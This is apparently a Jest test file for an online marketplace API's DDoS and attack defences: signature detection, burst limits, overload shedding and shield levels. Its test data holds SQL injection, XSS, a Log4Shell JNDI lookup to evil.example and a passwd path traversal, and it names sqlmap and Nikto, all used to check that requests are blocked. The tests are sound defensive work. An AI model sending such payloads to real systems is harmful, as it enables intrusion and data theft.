'use strict';

/**
 * The attack shield (DDoS and attack defence): attack signatures, the burst limit,
 * overload protection, shield levels (manual and automatic), paused sign-ups,
 * live traffic and the protection catalogue.
 * "Attackers" use documentation-range addresses (RFC 5737, 198.51.100.0/24) via X-Forwarded-For.
 */

const request = require('supertest');
const db = require('../src/config/database');
const settings = require('../src/services/settings.service');
const shield = require('../src/services/security/shield.service');
const traffic = require('../src/services/security/traffic.service');
const shieldMiddleware = require('../src/middleware/shield');
const { createApp } = require('../src/app');
const { bearer, adminLogin } = require('./helpers/api');

const app = createApp();
let admin;
let superAdmin;
let n = 0;
const nextIp = () => `198.51.100.${(n += 1)}`;
const from = (ip, extra = {}) => ({ 'X-Forwarded-For': ip, ...extra });
const shieldOn = (ip) => from(ip, { 'x-test-shield': 'on' });

const DEFAULTS = {
  'security.auto_block_enabled': false,
  'security.attack_block_threshold': 3,
  'security.burst_per_ip_per_ten_seconds': 150,
  'security.shield_pause_signups': false,
  'security.shield_mode': 'AUTO',
};
async function set(key, value) {
  await db.query('UPDATE settings SET value = $2 WHERE key = $1', [key, JSON.stringify(value)]);
  settings.clearCache();
}
const eventsFor = async (ip, type) =>
  (await db.query('SELECT * FROM security_events WHERE source_ip = $1 AND type = $2 ORDER BY id', [ip, type])).rows;
/** Events are recorded just after the refused request answers. */
async function until(fn, tries = 40) {
  for (let i = 0; i < tries; i += 1) {
    const v = await fn();
    if (v) return v;
    await new Promise((r) => setTimeout(r, 25));
  }
  return fn();
}
const sec = (method, url, token, body) =>
  request(app)[method](`/api/v1/admin/security${url}`).set(bearer(token)).send(body);

beforeAll(async () => {
  admin = await adminLogin(app, { role: 'ADMIN', fullName: 'Atieno Security' });
  superAdmin = await adminLogin(app, { role: 'SUPER_ADMIN', fullName: 'Kiprop Super' });
  await set('security.auto_block_enabled', true);
});
// The test database runs inside this process, which makes the server look busy. Pin the
// load to normal; the overload tests set their own.
const calmLoad = () =>
  jest.spyOn(traffic, 'load').mockReturnValue({ inFlight: 0, peakInFlight: 0, eventLoopDelayMs: 0 });
beforeEach(calmLoad);
afterEach(async () => {
  jest.restoreAllMocks();
  shield._reset();
  await set('security.shield_mode', 'AUTO');
});
afterAll(async () => {
  for (const [k, v] of Object.entries(DEFAULTS)) await set(k, v);
  await db.close();
});

// -----------------------------------------------------------------------------
describe('attack signatures', () => {
  it('answers scanners "not found", records them once, and blocks the address after a few', async () => {
    const ip = nextIp();
    for (const path of ['/.env', '/wp-login.php', '/.git/config']) {
      const res = await request(app).get(`/api/v1${path}`).set(from(ip));
      expect(res.status).toBe(404);
      expect(res.body.errorCode).toBe('NOT_FOUND'); // the same as any unknown address
    }
    const blocked = await request(app).get('/api/v1/categories').set(from(ip));
    expect(blocked.body.errorCode).toBe('IP_BLOCKED');
    const [event] = await until(() => eventsFor(ip, 'SCANNER_PROBE').then((e) => e.length && e));
    expect(event).toMatchObject({ classification: 'SUSPICIOUS' });
    expect(event.metadata.detail).toBe('/api/v1/.env');
    expect(await eventsFor(ip, 'SCANNER_PROBE')).toHaveLength(1); // once per 10 minutes, not per request
  });

  it('refuses known hacking tools', async () => {
    const ip = nextIp();
    const res = await request(app)
      .get('/api/v1/categories')
      .set(from(ip, { 'User-Agent': 'sqlmap/1.7.2#stable (https://sqlmap.org)' }));
    expect(res.status).toBe(400);
    expect(res.body.errorCode).toBe('REQUEST_REJECTED');
    const [event] = await until(() => eventsFor(ip, 'ATTACK_TOOL').then((e) => e.length && e));
    expect(event.metadata.userAgent).toMatch(/sqlmap/);
  });

  it('refuses injection and path tricks, but lets ordinary searches through', async () => {
    const ip = nextIp();
    const attacks = [
      "/products/search?q=1' OR '1'='1",
      '/products/search?q=x UNION SELECT password FROM users',
      '/products/search?q=<script>alert(1)</script>',
      '/products/search?q=${jndi:ldap://evil.example/a}',
      '/categories/..%2f..%2fetc%2fpasswd',
    ];
    for (const a of attacks) {
      const res = await request(app).get(`/api/v1${a}`).set(from(nextIp()));
      expect([a, res.body.errorCode]).toEqual([a, 'REQUEST_REJECTED']);
    }
    for (const ok of ["O'Brien 1=1 offers", 'select tomatoes', 'Union Avenue shop', 'sleep mask']) {
      const res = await request(app).get('/api/v1/products/search').query({ q: ok }).set(from(ip));
      expect([ok, res.body.errorCode]).not.toEqual([ok, 'REQUEST_REJECTED']);
    }
  });

  it('recognises each kind of signature', () => {
    const sig = (url, ua = 'Mozilla/5.0') => shieldMiddleware.signatureOf({ originalUrl: url, get: () => ua });
    expect(sig('/api/v1/phpmyadmin/index.php').kind).toBe('SCANNER_PROBE');
    expect(sig('/api/v1/categories', 'Nikto/2.5.0').kind).toBe('ATTACK_TOOL');
    expect(sig('/api/v1/x?id=1;DROP TABLE users').kind).toBe('INJECTION_ATTEMPT');
    expect(sig('/api/v1/x?q=1%27%20or%20%271%27%3D%271').kind).toBe('INJECTION_ATTEMPT'); // URL-encoded
    expect(sig('/api/v1/products?q=Nike%20shoes&page=2')).toBeNull();
    expect(sig('/api/v1/vendors/mama-njeri')).toBeNull();
  });
});

// -----------------------------------------------------------------------------
describe('burst limit', () => {
  it('cuts a flood from one address within seconds, and records it', async () => {
    await set('security.burst_per_ip_per_ten_seconds', 20);
    const ip = nextIp();
    const codes = [];
    for (let i = 0; i < 22; i += 1) codes.push((await request(app).get('/api/v1/categories').set(shieldOn(ip))).status);
    expect(codes.slice(0, 20).every((c) => c === 200)).toBe(true);
    const refused = await request(app).get('/api/v1/categories').set(shieldOn(ip));
    expect(refused.status).toBe(429);
    expect(refused.headers['retry-after']).toBe('10');
    expect((await request(app).get('/api/v1/categories').set(shieldOn(nextIp()))).status).toBe(200); // others unaffected
    const [event] = await until(() => eventsFor(ip, 'RATE_LIMIT_EXCEEDED').then((e) => e.length && e));
    expect(event.metadata).toMatchObject({ limit: 'burst', perTenSeconds: 20 });
  });

  it('under attack: a quarter of the limit, and the first breach blocks the address', async () => {
    await set('security.burst_per_ip_per_ten_seconds', 40);
    expect(
      (await sec('put', '/shield', superAdmin.token, { mode: 'UNDER_ATTACK', reason: 'Testing the attack shield' }))
        .status,
    ).toBe(200);
    const ip = nextIp();
    for (let i = 0; i < 10; i += 1)
      expect((await request(app).get('/api/v1/categories').set(shieldOn(ip))).status).toBe(200);
    expect((await request(app).get('/api/v1/categories').set(shieldOn(ip))).status).toBe(429);
    expect((await request(app).get('/api/v1/categories').set(shieldOn(ip))).body.errorCode).toBe('IP_BLOCKED');
  });
});

// -----------------------------------------------------------------------------
describe('overload protection', () => {
  it('answers "busy, try again" when the server is overloaded, but never refuses M-Pesa or admins', async () => {
    jest.spyOn(traffic, 'load').mockReturnValue({ inFlight: 5000, peakInFlight: 5000, eventLoopDelayMs: 0 });
    const ip = nextIp();
    const busy = await request(app).get('/api/v1/categories').set(shieldOn(ip));
    expect(busy.status).toBe(503);
    expect(busy.body.errorCode).toBe('SERVER_BUSY');
    expect(busy.headers['retry-after']).toBe('5');

    const mpesa = await request(app)
      .post('/api/v1/payments/mpesa/callback/not-a-real-token')
      .set(shieldOn(ip))
      .send({});
    expect(mpesa.body.errorCode).not.toBe('SERVER_BUSY');
    const security = await sec('get', '/traffic', admin.token).set('x-test-shield', 'on');
    expect(security.status).toBe(200);
  });

  it('also when the server is lagging', async () => {
    jest.spyOn(traffic, 'load').mockReturnValue({ inFlight: 1, peakInFlight: 1, eventLoopDelayMs: 2000 });
    expect((await request(app).get('/api/v1/categories').set(shieldOn(nextIp()))).body.errorCode).toBe('SERVER_BUSY');
  });
});

// -----------------------------------------------------------------------------
describe('shield levels', () => {
  const bucket = (t, total, extra = {}) => ({
    t,
    total,
    s2xx: total,
    s3xx: 0,
    s4xx: 0,
    s5xx: 0,
    blocked: 0,
    limited: 0,
    shed: 0,
    attack: 0,
    ms: 0,
    slowest: 0,
    ...extra,
  });
  function fillMinutes(now, normal, last, extra) {
    traffic._reset();
    const m = Math.floor(now / 60_000) - 1;
    for (let k = m - 30; k < m; k += 1) traffic._minutes.set(k, bucket(k, normal));
    traffic._minutes.set(m, bucket(m, last, extra));
  }

  it('AUTO rises at once with a surge, alerts, then steps down one level at a time after a calm period', async () => {
    const now = Date.now();
    fillMinutes(now, 100, 2500); // 25x normal
    expect(await shield.evaluate(now)).toBe('UNDER_ATTACK');
    const { rows } = await db.query(
      `SELECT * FROM security_events WHERE type = 'SHIELD_LEVEL_CHANGED' ORDER BY id DESC LIMIT 1`,
    );
    expect(rows[0]).toMatchObject({ severity: 'CRITICAL' });
    expect(rows[0].description).toMatch(/Normal → Under attack/);
    const alerts = await db.query(
      `SELECT 1 FROM notifications WHERE type = 'SECURITY_ALERT' AND data->>'securityEventId' = $1`,
      [String(rows[0].id)],
    );
    expect(alerts.rows.length).toBeGreaterThan(0); // everyone watching security is told

    fillMinutes(now, 100, 110); // calm again
    expect(await shield.evaluate(now)).toBe('UNDER_ATTACK'); // not straight away
    expect(await shield.evaluate(now + 10 * 60_000)).toBe('ELEVATED');
    expect(await shield.evaluate(now + 21 * 60_000)).toBe('NORMAL');
  });

  it('a busy but small site is never "under attack" (minimum volume)', async () => {
    const now = Date.now();
    fillMinutes(now, 5, 200); // 40x, but only 200 requests
    expect(await shield.evaluate(now)).toBe('NORMAL');
  });

  it('overload and attack signatures raise it to elevated', async () => {
    const now = Date.now();
    fillMinutes(now, 100, 100, { attack: 25 });
    expect(await shield.evaluate(now)).toBe('ELEVATED');
  });

  it('only a Super Admin (security.shield) can fix the level; it is audited and validated', async () => {
    expect(
      (await sec('put', '/shield', admin.token, { mode: 'NORMAL', reason: 'Not allowed for admins' })).status,
    ).toBe(403);
    expect((await sec('put', '/shield', superAdmin.token, { mode: 'PANIC', reason: 'Not a mode' })).status).toBe(422);
    const res = await sec('put', '/shield', superAdmin.token, { mode: 'ELEVATED', reason: 'Big promotion tonight' });
    expect(res.body.data).toMatchObject({ mode: 'ELEVATED', level: 'ELEVATED', label: 'Elevated' });
    const audit = await db.query(
      `SELECT * FROM audit_logs WHERE target_id = 'security.shield_mode' ORDER BY created_at DESC LIMIT 1`,
    );
    expect(audit.rows[0]).toMatchObject({ reason: 'Big promotion tonight' });
    // A fixed level holds even when traffic is calm.
    expect(await shield.evaluate(Date.now() + 60 * 60_000)).toBe('ELEVATED');
    const bad = await request(app)
      .patch('/api/v1/super-admin/settings/security.shield_mode')
      .set(bearer(superAdmin.token))
      .send({ value: 'PANIC', reason: 'Trying an invalid value' });
    expect(bad.status).toBe(422);
  });

  it('can pause sign-ups under attack, only when the Super Admin chose that', async () => {
    await sec('put', '/shield', superAdmin.token, { mode: 'UNDER_ATTACK', reason: 'Testing paused sign-ups' });
    const register = () => request(app).post('/api/v1/auth/register/customer').set(shieldOn(nextIp())).send({});
    expect((await register()).body.errorCode).not.toBe('SIGNUPS_PAUSED');
    await set('security.shield_pause_signups', true);
    const paused = await register();
    expect(paused.status).toBe(503);
    expect(paused.body.errorCode).toBe('SIGNUPS_PAUSED');
    expect((await request(app).get('/api/v1/categories').set(shieldOn(nextIp()))).status).toBe(200); // everything else works
    await set('security.shield_pause_signups', false);
  });
});

// -----------------------------------------------------------------------------
describe('Security Center views', () => {
  it('shows live traffic: per second and minute, refusals, busiest addresses and endpoints, server load', async () => {
    const ip = nextIp();
    for (let i = 0; i < 3; i += 1) await request(app).get('/api/v1/categories').set(from(ip));
    await request(app).get('/api/v1/wp-admin/').set(from(ip));
    const res = await sec('get', '/traffic', admin.token);
    expect(res.status).toBe(200);
    const t = res.body.data;
    expect(t.perSecond).toHaveLength(60);
    expect(t.perMinute).toHaveLength(60);
    expect(t.servers[0]).toMatchObject({ inFlight: expect.any(Number), eventLoopDelayMs: expect.any(Number) });
    const mine = t.topAddresses.find((a) => a.ip === ip);
    expect(mine).toMatchObject({ requests: 4, refused: 1 });
    expect(t.topEndpoints.some((e) => e.route === 'GET /api/v1/categories')).toBe(true);
    expect(t.perMinute.at(-1).attack).toBeGreaterThan(0);
  });

  it('never shows M-Pesa callback secrets in the busiest endpoints', async () => {
    await request(app).post('/api/v1/payments/mpesa/callback/s3cr3t-token-value').send({});
    const t = (await sec('get', '/traffic', admin.token)).body.data;
    expect(JSON.stringify(t)).not.toContain('s3cr3t-token-value');
  });

  it('lists every protection with its thresholds, last 24 hours and playbook', async () => {
    const res = await sec('get', '/protections', admin.token);
    expect(res.status).toBe(200);
    const p = res.body.data.protections;
    expect(p.length).toBeGreaterThanOrEqual(20);
    const burst = p.find((x) => x.id === 'burst-limit');
    expect(burst.settings.find((s) => s.key === 'security.burst_per_ip_per_ten_seconds')).toMatchObject({
      value: expect.any(Number),
      min: 20,
      max: 10000,
    });
    expect(burst.playbook.length).toBeGreaterThan(0);
    const scanners = p.find((x) => x.id === 'scanner-probes');
    expect(scanners.triggeredLast24h).toBeGreaterThan(0); // from the tests above
    expect(p.find((x) => x.id === 'network-ddos')).toMatchObject({ automatic: false });
    expect(res.body.data.shield).toMatchObject({ mode: 'AUTO' });
    // Every catalogue setting exists in the settings table.
    for (const x of p) for (const s of x.settings) expect([x.id, s.key, s.type]).not.toEqual([x.id, s.key, null]);
  });

  it('shows the shield to anyone who can view security', async () => {
    const res = await sec('get', '/shield', admin.token);
    expect(res.body.data).toMatchObject({ mode: 'AUTO', level: 'NORMAL', label: 'Normal' });
    expect(res.body.data.levels.map((l) => l.level)).toEqual(['NORMAL', 'ELEVATED', 'UNDER_ATTACK']);
  });
});
